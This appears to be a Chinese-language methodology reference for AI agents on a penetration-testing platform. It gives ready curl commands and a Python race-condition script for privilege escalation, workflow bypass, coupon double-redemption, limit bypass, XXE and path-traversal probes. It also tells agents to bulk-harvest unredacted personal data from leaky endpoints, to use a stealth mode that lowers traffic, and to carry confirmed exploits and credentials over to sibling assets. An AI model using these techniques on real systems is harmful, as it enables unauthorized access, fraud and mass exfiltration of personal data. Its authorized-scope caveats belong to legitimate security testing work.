# Vuln Hunting 参考

SKILL.md 的展开版。每节给：检查清单 → 具体手法 → 证据形态。

---

## 通用准备：画出「状态与角色图」

挖任何功能前，先把这张图画出来（写在脚本注释或 fact 的 detail 里）。**跳过这步就是盲打**。

```
功能：<功能名，如「修改资料」>
├─ 角色
│   ├─ 匿名（无认证）
│   ├─ 普通用户（自己账号 A）
│   └─ 管理员（自己账号 B）
├─ 状态
│   ├─ 初始 / 待审核 / 已发布 / 已下架
│   └─ …
├─ 步骤
│   ├─ S1 上传
│   ├─ S2 提交
│   ├─ S3 审核
│   └─ S4 发布
└─ 参数（每个标出：是否前端可见 / 是否前端可控 / 是否后端校验）
   ├─ userId   ← 出现在 URL/Body，前端可见，可控
   ├─ role     ← **只出现在请求体、界面里没有** ← 重点
   └─ price    ← 前端算出来的 ← 重点
```

**画完之后要问的三个问题**：
1. 哪些参数**界面上看不到**但请求里有？（→ 维度 4）
2. 哪些步骤**可以跳过**？（→ 维度 2）
3. 有哪些状态**不该允许操作**？（→ 维度 3）

---

## 维度 1：对象换位（越权）

### 检查清单
- [ ] 每一个带 ID 的参数（路径/body/query）
- [ ] 每一个标识身份/角色的字段（`uid` `user_id` `role` `is_admin` `dept_id` `tenant_id`）
- [ ] 每一个「对象类型」标记（`type` `kind` `object`）

### 手法

**水平越权（自己的两个对象）**
```bash
# 先用账号 A 拿到自己的对象 id
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders" | python3 -m json.tool | head -40
# 再把 id 换成账号 A 的另一个对象
curl -s -H "Authorization: Bearer $TOKEN_A" "https://t/api/orders/OTHER_ID" | head -c 500
```
成功标准：**返回了不属于该 token 的数据**（不是 403/404 空）。

**垂直越权（改角色字段）**
```bash
# 正常请求体里有 role 字段 → 改成 admin
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' \
  -d '{"nickname":"x","role":"admin","is_admin":true,"is_vip":1}' | head -c 500
```
**关键**：要拿到**正常的请求体**才能知道有哪些字段 → 先抓基线流量（`traffic_search`）。

**认证缺失**
```bash
# 完全去掉认证头
curl -s "https://t/api/user/info" | head -c 300
# 用无效 token
curl -s -H "Authorization: Bearer invalid" "https://t/api/user/info" | head -c 300
```

**类型混淆**
```bash
for v in 0 -1 999999999 abc null [] ""; do
  echo "--- $v ---"
  curl -s "https://t/api/order/$v" | head -c 200; echo
done
```

### 证据形态
```
账号 A（uid=1001，普通用户）携带自己的 token，
GET /api/orders/2002（2002 属于账号 A 的另一个对象）返回了完整订单数据，
而同接口请求账号 B 的对象 3003 返回 403。
→ 水平越权，边界仅按对象归属校验、未校验与 token 的绑定关系
```
记录：A/B 两个 uid、两个对象 id、两次请求的响应差异。

---

## 维度 2：流程拆解（跳过步骤 / 直接调后续接口）

### 检查清单
- [ ] 从基线流量里挑出**同一个功能的多个接口**
- [ ] 按请求顺序排出步骤 S1→S2→S3
- [ ] 找出哪些 S 步骤是「提交后由服务端自动做」的

### 手法

**直接调末步**
```bash
# 从流量里看到：S1 POST /upload → S2 POST /order → S3 POST /order/confirm
# 只调 S3：
curl -s -X POST "https://t/api/order/confirm" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"orderId":1001}' | head -c 400
```

**跳过校验**（注册/验证/支付/审核/风控）
```bash
# 注册流程要邮箱验证码 → 直接调「设置密码」那一步
curl -s -X POST "https://t/api/user/set-password" -H 'Content-Type: application/json' \
  -d '{"email":"a@b.c","password":"x"}' | head -c 400
```

**重放（幂等性）**
```bash
# 同一请求发两次，看是否重复扣款/重复发货/重复发券
# 响应存到本意图工作目录（平台规约：中间产物不落 /tmp）
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem1.txt
sleep 1
curl -s -i -X POST "https://t/api/coupon/redeem" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"couponId":9}' > redeem2.txt
```
再调 `diff_responses`（`file_a=redeem1.txt`、`file_b=redeem2.txt`）：
**无结构性差异 = 幂等**；有值差异（尤其数量/余额/状态类字段）= **重复生效**。
不要用 `diff` 逐字节比——响应里的时间戳/requestId 每次都不同，会误判成"两次不同"。

### 证据形态
```
正常流程：POST /api/order（返回 orderId=1001，status=pending）
→ POST /api/order/confirm（返回 success）
绕过：未创建订单，直接 POST /api/order/confirm {"orderId":1001} → 返回 success
→ 后端未校验订单存在性与归属，前置状态检查缺失
```

---

## 维度 3：状态机（非法转移 / 竞态）

### 检查清单
- [ ] 目标对象有没有生命周期（状态字段）
- [ ] 每个状态允许哪些操作
- [ ] 操作之间有没有「前置状态」校验

### 手法

**非法状态转移**
```bash
# 状态机：pending → paid → shipped → done
# 未支付就确认收货
curl -s -X POST "https://t/api/order/1001/confirm-receipt" -H "Authorization: Bearer $TOKEN" | head -c 400
# 已完成的订单再取消
curl -s -X POST "https://t/api/order/1001/cancel" -H "Authorization: Bearer $TOKEN" | head -c 400
```

**竞态（默认 20–50 并发同步屏障 / `web_test_race_condition`，仅 `ARTEX_STEALTH_MODE=on` 时缩为 2–5）**
```python
# 竞态验证脚本（写到本意图工作目录）
import concurrent.futures, os, requests, sys, threading
URL = "https://t/api/coupon/redeem"
TOK = sys.argv[1] if len(sys.argv) > 1 else ""
WORKERS = 3 if os.getenv("ARTEX_STEALTH_MODE") == "on" else 30
H = {"Authorization": f"Bearer {TOK}", "Content-Type": "application/json"}
barrier = threading.Barrier(WORKERS)
def hit(i):
    barrier.wait(timeout=10)
    r = requests.post(URL, headers=H, json={"couponId": 9}, timeout=10)
    return i, r.status_code, r.text[:200]
with concurrent.futures.ThreadPoolExecutor(max_workers=WORKERS) as ex:
    for i, code, body in ex.map(hit, range(WORKERS)):
        print(i, code, body)
```
**看什么**：多个请求里**是否都返回 success**（或出现异常状态/重复副作用）。
**不要提前放弃**：即使存在数据库唯一索引，也必须实测应用层竞态（先读后写 TOCTOU、缓存/分布式锁缺失、非原子状态流转、异步回调或空值窗口均可触发可利用竞态）。

**TOCTOU**（检查后使用）：先查余额/权限，再执行，中间状态被改。

### 证据形态
```
对 POST /api/coupon/redeem {"couponId":9} 同时发起 5 个请求，
返回体里 5 条全部为 {"success":true}，而优惠券券面额为 100 元。
单发一次时后端会校验该券是否已核销 → 说明校验与写入之间无原子性（无唯一约束、无锁），
5 个请求全部核销成功 → 超额核销。
```

---

## 维度 4：数据边界（信任边界 / 注入 / 二阶注入）

### 检查清单
- [ ] 每个请求参数的**来源**：URL？Body？Header？Cookie？
- [ ] 哪些参数在**前端 JS 里被赋值**（说明后端可能信任前端）
- [ ] 哪些参数**界面上看不到**（隐藏参数）
- [ ] 哪些数据会**存下来**（评论/昵称/文件/备注）→ 二阶注入候选

### 手法

**隐藏参数探测**
```bash
# 从基线流量里拿到正常 body，再逐个加字段试
for f in role is_admin is_vip level price status user_id uid group_id; do
  printf "%-10s " "$f"
  curl -s -o /dev/null -w "%{http_code} " -X POST "https://t/api/user/update" \
    -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
    -d "{\"nickname\":\"t\",\"$f\":1}"
  echo
done
```
**判读**：某个字段返回 200 且**后续状态真的变了**才算（用另一个账号/接口确认）。

**注入点定位**
- 找点优先级：报错信息 → 参数回显 → 布尔差异（`and 1=1` vs `and 1=2` 响应差异）→ 时间差异
- **不要用** `; DROP TABLE` 之类破坏性 payload 验证（违反平台拦截规则且不可逆）
- 用**无害**的差异型 payload 证明可控性

**二阶注入**
```bash
# 1) 存：把 payload 当昵称/评论提交
curl -s -X POST "https://t/api/comment" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"content":"MARKER_TEST"}' | head -c 200
# 2) 触发：找一个会把这条数据渲染/解析出来的地方（管理后台列表、导出、通知）
#    → 观察 MARKER_TEST 是否被当成语法解析
```

### 证据形态
```
POST /api/user/update 请求体含 {"role":"user"}（界面上无此字段），
提交 {"role":"admin"} 后返回 200，且用账号 A 重新登录后
GET /api/user/info 返回 {"role":"admin"} —— 后端直接采信前端传入的角色字段。
```

---

## 维度 5：资源假设

### 检查清单
- [ ] 有没有「只能存在一个」的资源（用户名、订单号、券码、邀请码）
- [ ] 有没有「限额」（每日次数、额度、并发数、长度）
- [ ] 有没有「有序」（审批、发布、上架）
- [ ] 有没有「必须存在」的前置对象

### 手法

**唯一性假设**
```python
# 并发注册同一用户名 / 核销同一券码 / 领取同一邀请码
# 见维度 3 的并发脚本模板
```

**限额绕过**
```bash
# 单次 1 个 → 试批量
curl -s -X POST "https://t/api/claim" -H "Authorization: Bearer $TOKEN" \
  -H 'Content-Type: application/json' -d '{"count":100}' | head -c 300
# 计数器在前端 → 试直接调领取接口（绕过前端计数）
```

**长度/大小假设**
```bash
# 超长输入（1024/4096/65536）看是否截断后校验失效
python3 -c "print('A'*70000)" > payload.txt
# 用文件传参：
curl -s -X POST "https://t/api/profile" -H "Authorization: Bearer $TOKEN" \
  --data-urlencode "name@payload.txt" | head -c 300
```

### 证据形态
```
POST /api/claim {"count":1} 单次领取 1 张券；
POST /api/claim {"count":100} 返回 200 且券包增加 100 张 ——
后端未对单次领取数量做上限校验（限额假设不成立）。
```

---

## 维度 6：错误路径

### 检查清单
- [ ] 每个接口的**非法输入**响应
- [ ] 「不存在」与「无权限」的响应差异
- [ ] 错误响应体里有没有敏感信息

### 手法

**报错泄露**
```bash
# 非法类型 / 非法格式 / 超长 / 特殊字符
for v in "1" "'" "\"" "<script>" "../../etc/passwd" "-1" "1e999" "null"; do
  echo "--- $v ---"
  curl -s "https://t/api/item/$v" | head -c 200; echo
done
```
**看什么**：堆栈trace、SQL片段、文件路径、内网地址、密钥片段、框架版本号。

**存在性枚举**
```bash
# 对比「不存在」与「存在但无权限」两种响应
# 两个响应都存到本意图工作目录（平台规约：中间产物不落 /tmp）
curl -s -i "https://t/api/user/999999" > user_999999.txt   # 不存在的
curl -s -i "https://t/api/user/1001"  > user_1001.txt     # 别人的
```
再调 `diff_responses`（给 `file_a=user_999999.txt`、`file_b=user_1001.txt`）：
**状态码不同或 JSON 键集合不同 → 可枚举**。工具会滤掉时间戳/trace id 这类噪声，
只留真正的结构性差异。
（工具的 `enumerable` 字段直接给这个判断，但**差异本身不是漏洞**——还要确认
"存在但无权限"返回的内容里没泄露他人数据；那才是越权。）

**失败放行**
```python
# 让前置校验失败（如缺字段/错格式），看后续步骤是否仍被执行
# 典型：上传接口校验文件类型失败，但文件已落盘
```

### 证据形态
```
GET /api/item/abc（非数字 id）返回 500，响应体含
"SQLSTATE[42S02]: Base table or view not found: 1146 Table 'app.users' doesn't exist"
—— 报错未做统一处理，向外泄露表名与数据库类型。
```

---

## 维度 7：组合

### 检查清单
- [ ] 「能改的数据」里有没有「决定权限/价格/状态的字段」
- [ ] 「写进去」的内容会不会在「别处」被解析
- [ ] 「上传」的文件会不会被「后端解析」
- [ ] 「拿到的东西」（token/ticket/临时凭证）能不能用在别处

### 手法

**提权链**
```bash
# 1) 低权账号能改的字段里有没有能影响权限的
curl -s -X PUT "https://t/api/user/profile" -H "Authorization: Bearer $TOKEN_LOW" \
  -H 'Content-Type: application/json' -d '{"dept_id":1,"is_manager":true}' | head -c 300
# 2) 重新登录拿新权限，再看能不能访问管理接口
curl -s -H "Authorization: Bearer $TOKEN_NEW" "https://t/api/admin/users" | head -c 300
```

**上传 + 解析**
```bash
# 上传后后端会不会解析？试 SVG（内含 XXE）/ 压缩包（Zip Slip）/ 图片（ImageTragick）
# 名字带 ../ 观察是否落到意外路径
curl -s -F "file=@payload.svg" "https://t/api/upload" -H "Authorization: Bearer $TOKEN" | head -c 300
```

**缓存投毒**
```bash
# 改内容后，另一个身份/无痕窗口看到的还是旧内容？
# 观察响应头里的 cache 指令：X-Cache / Cache-Control / Age
curl -s -D - -o /dev/null "https://t/api/news/1" | grep -iE "cache|age|etag"
```

### 证据形态
```
上传接口接受 SVG 并原样存储（响应体返回可访问 URL /uploads/xxx.svg）；
该 SVG 内含 <!ENTITY xxe SYSTEM "file:///etc/passwd">，
管理员在后台「查看上传」页渲染该文件时触发实体解析。
（验证只用无害实体，不读真实密钥文件。）
```

---

## 证据记录模板（写回时照此组织）

**finding（已确认）**：
```
【行为】正常请求 vs 异常请求 的具体差异
【前提】账号 A（uid=?，角色=?）/ 对象 id=? / 并发数=?
【复现】完整可复现步骤（命令 + 关键参数）
【影响】成功后发生了什么（读了谁的数据 / 多了几张券 / 覆盖了谁的配置）
【反证】换身份/换参数顺序/换客户端后仍成立
【无害性】证明过程未造成破坏
```

**fact（未确认）**：
```
【嫌疑点】哪个接口的哪个行为可疑
【现象】观察到什么（报错差异/状态码差异/响应长度差异）
【为何未确认】缺什么条件（需要一个 X 账号 / 某参数没找到 / 竞态未复现）
【下一步】规划者可以派什么意图来确认
```

---

## 维度 8：数据面最大化（非破坏取数，v0.4.34）

适用于**已确认未授权/越权可读数据**的端点（典型：测试控制器、网关白名单漏配、免鉴权
列表/导出接口）。目标不是"能读到一条"，而是**在不破坏业务的前提下，把影响力证明到
最大**——官方核验看的是记录规模、字段敏感度和跨子系统覆盖面。

### 检查清单

1. **同前缀兄弟端点**：同一控制器/前缀下的只读端点逐个探活（列表 list/page、查询
   query/find/get、导出 export/download/excel/pdf、统计 stat/count、字典 dict/type）。
   探活与取数分离：先空体/最小参数看状态码与响应形状，再补参数取全量。
2. **参数面**：分页（page/pageNo/pageSize/size/limit/offset）、时间窗（startDate/
   endDate/beginTime/endTime）、状态与筛选（status/type/orgId/deptId/keyword）。
   换参数对比条数变化，找到真正的全量口径（很多接口默认只回第一页/最近一天）。
3. **数据边界**：单请求条数上限、最大分页深度、是否支持全量导出；跨子系统（同一网关
   后的其他服务前缀）是否有同样漏配。
4. **副作用端点**：sendMsg/notify/push、clear-cache/refresh、delete/remove/cancel、
   pay/refund/confirm、update/edit/save、export-async 等**只验证存在性，不执行**；
   报告写"具备 X 能力面，未执行以保持业务不破坏"。
5. **取数纪律**：只读（GET/POST 查询语义）；分页/批量之间 sleep 0.3–1s；单次响应过大
   时落盘不要反复重下；全量数据存本意图工作目录，关键样本 `save_evidence` 登记
   （**明文保真，不打码不脱敏**——第一方递交官方核验）。
6. **证明结构**：记录条数 + 字段清单（哪些 PII/财务/凭据字段）+ 时间覆盖范围 +
   跨系统/跨接口覆盖 + 基线对照（同服务真实业务接口 401 而该端点 200）。

### 反模式

- 只取 1 条就报"未授权访问"（影响证明弱，评级上不去）。
- 用默认参数取一页就当"全量"（先确认默认页大小与总条数字段）。
- 对导出/查询类接口用写操作"测试"（破坏业务，红线）。
- 拿到数据后不落盘、只把前几条贴进 evidence（无法证明规模）。

## 维度 9：同族迁移（variant hunting，v0.4.35）

确认一个漏洞后，最高效的下一步不是换新目标，而是**把同一机理复制到同族资产**——
这是人类研究者最常用的"一破全破"杠杆。sapper-v2 的证据是：同族情报广播能让一个
突破口在 30 秒内变成多条并行的验证线。

### 检查清单

1. **同产品/同版本/同框架**：确认指纹（footer/JS/header/报错页/版本号），在**任务
   范围内**全量搜同款组件——同 CMS 的其他站点、同网关后的兄弟微服务（mib-*）、
   同测试控制器前缀、同中间件（Nacos/Druid/Actuator/MinIO/Redis）。
2. **同资产族**：同一根域名/ICP/子域批次的站点；同 IP 段内同端口同 banner 的服务；
   同一套 SSO/网关下的不同业务系统。
3. **同机理变体**：未授权读 → 兄弟只读端点/导出接口；IDOR → 相邻对象 id/批量接口；
   登录绕过 → 同产品的其他登录入口；上传 → 同框架的其他上传点。
4. **复用线索**：把已确认的 PoC、路径、参数、凭据写进 variant 意图的 summary，
   worker 直接拿去验证，不重新摸索。
5. **边界**：variant 必须锚定 task_scope 内资产；跨域/跨客户资产一律不碰（授权红线）。

### 反模式

- 确认一个漏洞就换新目标（浪费已建立的指纹与路径认知）。
- 只搜同域名不搜同产品（同 CMS 的其他客户站点往往同样脆弱，但**必须在本任务授权
  范围内**）。
- variant 意图不写清"验证什么同款机理"，worker 只能重新盲搜。

## 平台工具速查

| 场景 | 用法 |
|---|---|
| 拿基线流量 | `traffic_search`（必须指定 host）→ `traffic_get(id)` 看原文 |
| 大响应 | `traffic_blob(hash)` 分段取 |
| 并发脚本 | 优先调用 `web_test_race_condition`（HTTP/2 单包），或写到**本意图工作目录**用 `python3` 同步屏障跑 20–50 并发（`ARTEX_STEALTH_MODE=on` 时 2–5） |
| 参数差异对照 | 两个响应存成文件后用 `diff_responses` 工具（结构化差分，自动滤噪声；不要用 `diff` 逐字节比——时间戳不同就报"不同"） |
| 目录/参数枚举 | `ffuf` / `feroxbuster` / `gobuster` |
| 端点枚举 | `katana`（爬路径） |
| 中间件协议 | 宿主环境页「中间件协议」组（gmqtt/pika/pymongo/zeep/netmiko…） |
